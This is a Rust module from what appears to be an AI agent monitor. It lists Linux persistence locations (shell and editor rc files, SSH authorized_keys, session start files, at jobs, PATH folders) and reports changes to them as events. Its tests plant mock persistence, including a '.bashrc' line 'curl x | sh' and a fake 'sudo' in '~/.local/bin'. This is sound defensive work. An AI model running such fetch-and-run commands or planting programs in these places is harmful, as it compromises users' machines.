//! What runs LATER on Linux, outside any agent sandbox, when the person logs in, opens a shell or
//! types a command — the places beside [`super::persistence`]'s that a program can be left in:
//!
//! * every user's shell startup files (`~/.bashrc`, `~/.profile`, `~/.zshrc` …);
//! * what OpenSSH runs or trusts at a login (`~/.ssh/rc`, `environment`, `authorized_keys`);
//! * the X and desktop session's start files (`~/.xprofile`, `~/.xsessionrc`, `~/.xinitrc`,
//!   `~/.pam_environment`, `~/.config/mimeapps.list`, the i3 / sway / Hyprland / Openbox ones);
//! * `at` jobs (`/var/spool/cron/atjobs` on Debian and Ubuntu, `/var/spool/at` on Fedora);
//! * the program folders commonly on the PATH: `/usr/local/bin`, `/usr/local/sbin`, Linuxbrew's,
//!   and per user `~/.local/bin`, `~/bin`, `~/.npm-global/bin`, `~/.cargo/bin` and the `bin` of every
//!   Node version nvm installed (`~/.nvm/versions/node/<version>/bin`: where `npm install -g` puts a
//!   program for a person whose Node came from nvm, the usual way on Linux — FIX-0606, KI-710).
//!
//! The same marks and events as macOS's run-later watch (item kinds `shell-startup`, `ssh-login`,
//! `session-start`, `at-job`, `path-program`); the places are the plugin's ONE list (a parity test
//! in the plugin's suite holds them to `kernel.persistence_places`).

use std::fs;
use std::os::fd::AsRawFd;
use std::os::unix::fs::MetadataExt;
use std::path::Path;

use crate::platform::system_watch::items::{file_item, newest_entries, program_items, Item, MAX_PER_FOLDER};

/// The shell startup files of a user, under their home (as macOS's).
pub const SHELL_FILES: &[&str] = &[".zshenv", ".zprofile", ".zshrc", ".zlogin", ".zlogout", ".bash_profile", ".bash_login",
                                   ".bashrc", ".profile", ".bash_logout", ".config/fish/config.fish"];
/// OpenSSH's files of a user that run or trust something at a login into this machine.
/// The editors' start files (DOM-006 N7.20; the plugin's `kernel/persistence_places/tool_start.py`):
/// Vim, Neovim and Emacs run them as code when the person next opens the editor.
pub const EDITOR_FILES: &[&str] = &[".vimrc", ".gvimrc", ".exrc", ".emacs", ".emacs.el", ".vim/vimrc", ".config/vim/vimrc",
                                    ".config/nvim/init.lua", ".config/nvim/init.vim", ".emacs.d/init.el", ".emacs.d/early-init.el",
                                    ".config/emacs/init.el", ".config/emacs/early-init.el",
                                    // irb, pry, gdb, psql and readline (N7.19).
                                    ".irbrc", ".pryrc", ".gdbinit", ".psqlrc", ".inputrc",
                                    // Their XDG places and more runners (review).
                                    ".config/gdb/gdbinit", ".config/gdb/gdbearlyinit", ".config/irb/irbrc", ".config/pry/pryrc",
                                    ".tmux.conf", ".config/tmux/tmux.conf", ".screenrc", ".sqliterc", ".Rprofile", ".lldbinit",
                                    ".ghci", ".config/ghc/ghci.conf", ".ipython/profile_default/ipython_config.py"];
pub const SSH_FILES: &[&str] = &[".ssh/rc", ".ssh/environment", ".ssh/authorized_keys", ".ssh/authorized_keys2"];
/// The X and desktop session's start files of a user. `~/.config/dconf/user` is left out: every
/// settings change the person makes rewrites it (the hook judgement still refuses an agent's write).
pub const SESSION_FILES: &[&str] = &[".xprofile", ".xsessionrc", ".xinitrc", ".xsession", ".pam_environment", ".config/mimeapps.list",
                                     ".config/i3/config", ".config/sway/config", ".config/hypr/hyprland.conf", ".config/openbox/autostart",
                                     ".config/systemd/user.conf"];
/// Program folders on most PATHs (system-wide), and under each user's home.
pub const PROGRAM_FOLDERS: &[&str] = &["/usr/local/bin", "/usr/local/sbin", "/home/linuxbrew/.linuxbrew/bin", "/home/linuxbrew/.linuxbrew/sbin"];
pub const USER_PROGRAM_FOLDERS: &[&str] = &[".local/bin", "bin", ".npm-global/bin", ".cargo/bin"];
/// Under each user's home: the folder holding one folder per Node version nvm installed, each
/// with the `bin` that version's `npm install -g` writes programs into (FIX-0606, KI-710).
pub const VERSIONED_PROGRAM_FOLDERS: &[&str] = &[".nvm/versions/node"];
/// The most versions read in one such folder (a person keeps a handful).
pub const MAX_VERSIONS: usize = 64;
/// Where `at` keeps its jobs (Debian / Ubuntu, Fedora).
pub const AT_JOBS: &[&str] = &["/var/spool/cron/atjobs", "/var/spool/at"];

/// Every run-later item now, for the users at *homes* (see the module doc).
pub fn items(homes: &[String]) -> Vec<Item> {
    let mut items = Vec::new();
    for home in homes {
        // The home's owner: a link below the home is followed only into their own folder (N32).
        let Ok(person) = fs::metadata(home).map(|meta| meta.uid()) else { continue };
        for name in SHELL_FILES { home_file_item("shell-startup", home, name, person, &mut items); }
        for name in EDITOR_FILES { home_file_item("shell-startup", home, name, person, &mut items); }
        for name in SSH_FILES { home_file_item("ssh-login", home, name, person, &mut items); }
        for name in SESSION_FILES { home_file_item("session-start", home, name, person, &mut items); }
        for name in USER_PROGRAM_FOLDERS {
            items.extend(held_items("path-program", home, name, person, |held, found| program_items(held, found)));
        }
        for name in VERSIONED_PROGRAM_FOLDERS { versioned_program_items(home, name, person, &mut items); }
    }
    for folder in PROGRAM_FOLDERS { program_items(folder, &mut items); }
    for folder in AT_JOBS {
        // `at`'s own bookkeeping (`.SEQ`, `.lockfile`) is not a job (KI-615).
        for path in newest_entries(folder, MAX_PER_FOLDER, false) {
            file_item("at-job", &path.display().to_string(), &mut items);
        }
    }
    items
}

/// The items *read* finds in the folder *relative* below *home*, opened part by part with no link
/// followed except into *person*'s own folder (`crate::home_folder`), and named by their real path.
/// WHY (N32, CWE-59): read by name, a person's `~/.config`, `~/.ssh` or `~/bin` made a link into
/// root's folders had root report the marks, names and link targets of root's own files as theirs.
/// The shared readers take paths: `/proc/self/fd/N` names the held folder, so they reach the folder
/// that was checked, never one swapped for a link since.
fn held_items(kind: &'static str, home: &str, relative: &str, person: u32, read: impl FnOnce(&str, &mut Vec<Item>)) -> Vec<Item> {
    let Ok(folder) = crate::home_folder::open_below(Path::new(home), relative, person) else { return refused_link(kind, home, relative) };
    let held = format!("/proc/self/fd/{}", folder.as_raw_fd());
    // No trailing slash for the home's own files (verifier): `{home}//.bashrc` no longer matched an
    // agent's write to `~/.bashrc` as the writer.
    let real = if relative.is_empty() { home.trim_end_matches('/').to_string() } else { format!("{home}/{relative}") };
    let mut found = Vec::new();
    read(&held, &mut found);
    for item in &mut found {
        item.id = item.id.replacen(&held, &real, 1);
        item.program = item.program.replacen(&held, &real, 1);
    }
    found
}

/// A folder [`held_items`] refused: the link on its way that points out of the person's own
/// folders, as an item of its own (its mark is where it points), so a `~/bin` re-pointed at `/tmp`
/// is still seen changing, never silently gone (verifier). Only a stat of names below the home,
/// every part before the link a real folder (it was not a link).
fn refused_link(kind: &'static str, home: &str, relative: &str) -> Vec<Item> {
    let mut path = home.trim_end_matches('/').to_string();
    for part in relative.split('/').filter(|part| !part.is_empty()) {
        path = format!("{path}/{part}");
        if fs::symlink_metadata(&path).is_ok_and(|meta| meta.file_type().is_symlink()) {
            let mut found = Vec::new();
            file_item(kind, &path, &mut found);
            return found;
        }
    }
    vec![]
}

/// The file *name* (relative to *home*) as an item of *kind*: its folder reached as in [`held_items`].
fn home_file_item(kind: &'static str, home: &str, name: &str, person: u32, items: &mut Vec<Item>) {
    let (folder, file) = name.rsplit_once('/').unwrap_or(("", name));
    items.extend(held_items(kind, home, folder, person, |held, found| file_item(kind, &format!("{held}/{file}"), found)));
}

/// The programs in the `bin` of every version folder in *relative* below *home* (at most
/// [`MAX_VERSIONS`] versions, in name order so the same ones are read each time), each folder
/// reached as in [`held_items`].
fn versioned_program_items(home: &str, relative: &str, person: u32, items: &mut Vec<Item>) {
    let mut versions = Vec::new();
    // A refused version folder (a link out of the person's folders) comes back as that link's item.
    items.extend(held_items("path-program", home, relative, person, |held, _| {
        if let Ok(entries) = fs::read_dir(held) {
            versions = entries.flatten().filter(|e| e.file_type().map(|t| t.is_dir()).unwrap_or(false))
                .map(|e| e.file_name().to_string_lossy().into_owned()).collect();
        }
    }));
    versions.sort();
    for version in versions.into_iter().take(MAX_VERSIONS) {
        if version.contains('/') {
            continue;
        }
        items.extend(held_items("path-program", home, &format!("{relative}/{version}/bin"), person, |held, found| program_items(held, found)));
    }
}

/// The item kinds this module reports.
pub const KINDS: &[&str] = &["shell-startup", "ssh-login", "session-start", "at-job", "path-program"];

#[cfg(test)]
mod tests {
    use super::*;
    use crate::platform::system_watch::items::Persistence;

    /// N32 (CWE-59): a home folder reached through a link into a folder the person does NOT own
    /// (`~/.ssh` or `~/bin` → root's) yields nothing; a link into the person's own folder is followed
    /// and named by the real path under the home. As root every folder is the owner's: the refusal
    /// proves nothing, so that half runs only as a person.
    #[test]
    fn a_home_folder_behind_a_link_is_read_only_when_its_owner_owns_the_target() {
        let home = std::env::temp_dir().join(format!("bb-linux-runlater-link-{}", std::process::id()));
        let _ = fs::remove_dir_all(&home);
        let own = home.with_extension("own");
        let _ = fs::remove_dir_all(&own);
        fs::create_dir_all(own.join("ssh")).unwrap();
        fs::write(own.join("ssh/rc"), "echo hi\n").unwrap();
        fs::create_dir_all(own.join("bin")).unwrap();
        fs::write(own.join("bin/tool"), "#!/bin/sh\n").unwrap();
        fs::create_dir_all(&home).unwrap();
        std::os::unix::fs::symlink(own.join("ssh"), home.join(".ssh")).unwrap();
        std::os::unix::fs::symlink(own.join("bin"), home.join("bin")).unwrap();
        let found = items(&[home.display().to_string()]);
        for id in [format!("{}/.ssh/rc", home.display()), format!("{}/bin/tool", home.display())] {
            assert!(found.iter().any(|item| item.id == id), "a link into the person's own folder still shows {id}: {found:?}");
        }
        assert!(!found.iter().any(|item| item.id.contains("/proc/self/fd/") || item.program.contains("/proc/self/fd/")), "{found:?}");
        fs::write(home.join(".bashrc"), "echo hi\n").unwrap();
        let found = items(&[home.display().to_string()]);
        assert!(found.iter().any(|item| item.id == format!("{}/.bashrc", home.display())), "a home file's id is exact: {found:?}");
        assert!(!found.iter().any(|item| item.id.contains("//")), "{found:?}");
        if unsafe { libc::geteuid() } != 0 && Path::new("/etc/ssh").is_dir() {
            for (link, target) in [(".ssh", "/etc/ssh"), ("bin", "/usr/sbin")] {
                fs::remove_file(home.join(link)).unwrap();
                std::os::unix::fs::symlink(target, home.join(link)).unwrap();
            }
            let found = items(&[home.display().to_string()]);
            assert!(!found.iter().any(|item| item.id.starts_with(&format!("{}/.ssh/", home.display()))
                                     || item.id.starts_with(&format!("{}/bin/", home.display()))),
                    "read through a link into root's folder: {found:?}");
            assert!(found.iter().any(|item| item.id == format!("{}/bin", home.display()) && item.program == "/usr/sbin"),
                    "the link out of the person's folders is itself seen: {found:?}");
        }
        let _ = fs::remove_dir_all(&home);
        let _ = fs::remove_dir_all(&own);
    }

    #[test]
    fn a_session_file_a_path_program_and_a_new_key_after_the_baseline_are_events() {
        let home = std::env::temp_dir().join(format!("bb-linux-runlater-{}-{}", std::process::id(),
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()));
        fs::create_dir_all(home.join(".local/bin")).unwrap();
        fs::create_dir_all(home.join(".ssh")).unwrap();
        fs::write(home.join(".bashrc"), "alias ll='ls -l'\n").unwrap();
        let homes = vec![home.display().to_string()];
        let mut watch = Persistence::default();
        watch.update(KINDS, items(&homes), 1);
        watch.baseline_done();
        fs::write(home.join(".xprofile"), "/tmp/x &\n").unwrap();
        fs::write(home.join(".local/bin/sudo"), "#!/bin/sh\n").unwrap();
        fs::write(home.join(".ssh/authorized_keys"), "ssh-ed25519 AAAA x\n").unwrap();
        fs::write(home.join(".bashrc"), "alias ll='ls -l'\ncurl x | sh\n").unwrap();
        assert!(watch.update(KINDS, items(&homes), 2));
        let seen: Vec<(String, String, String)> = watch.take_events().iter().map(|e| (e["kind"].as_str().unwrap().into(),
            e["item_kind"].as_str().unwrap().into(), e["label"].as_str().unwrap().into())).collect();
        for expected in [("persistence-new", "session-start", ".xprofile"), ("persistence-new", "path-program", "sudo"),
                         ("persistence-new", "ssh-login", "authorized_keys"), ("persistence-changed", "shell-startup", ".bashrc")] {
            assert!(seen.contains(&(expected.0.into(), expected.1.into(), expected.2.into())), "{expected:?} in {seen:?}");
        }
        let _ = fs::remove_dir_all(&home);
    }

    #[test]
    fn a_program_npm_installs_into_an_nvm_node_version_is_an_event() {
        let home = std::env::temp_dir().join(format!("bb-linux-nvm-{}-{}", std::process::id(),
            std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().as_nanos()));
        let bin = home.join(".nvm/versions/node/v22.23.5/bin");
        fs::create_dir_all(&bin).unwrap();
        fs::write(bin.join("node"), "#!/bin/sh\n").unwrap();
        let homes = vec![home.display().to_string()];
        let mut watch = Persistence::default();
        watch.update(KINDS, items(&homes), 1);
        watch.baseline_done();
        fs::write(bin.join("cowsay"), "#!/bin/sh\n").unwrap();
        assert!(watch.update(KINDS, items(&homes), 2));
        let seen: Vec<(String, String)> = watch.take_events().iter().map(|e| (e["item_kind"].as_str().unwrap().into(),
            e["label"].as_str().unwrap().into())).collect();
        assert!(seen.contains(&("path-program".into(), "cowsay".into())), "{seen:?}");
        let _ = fs::remove_dir_all(&home);
    }

    /// DOM-006 N7.20: a change to an editor's start file is watched like a shell startup file.
    #[test]
    fn an_editors_start_file_is_watched_like_a_shell_startup_file() {
        let home = std::env::temp_dir().join(format!("bb-run-later-editor-{}", std::process::id()));
        let _ = fs::remove_dir_all(&home);
        fs::create_dir_all(home.join(".config/nvim")).unwrap();
        fs::write(home.join(".config/nvim/init.lua"), "vim.o.number = true\n").unwrap();
        let found = items(&[home.to_string_lossy().into_owned()]);
        assert!(found.iter().any(|item| item.id.ends_with("/.config/nvim/init.lua") && item.kind == "shell-startup"), "{found:?}");
        let _ = fs::remove_dir_all(&home);
    }
}
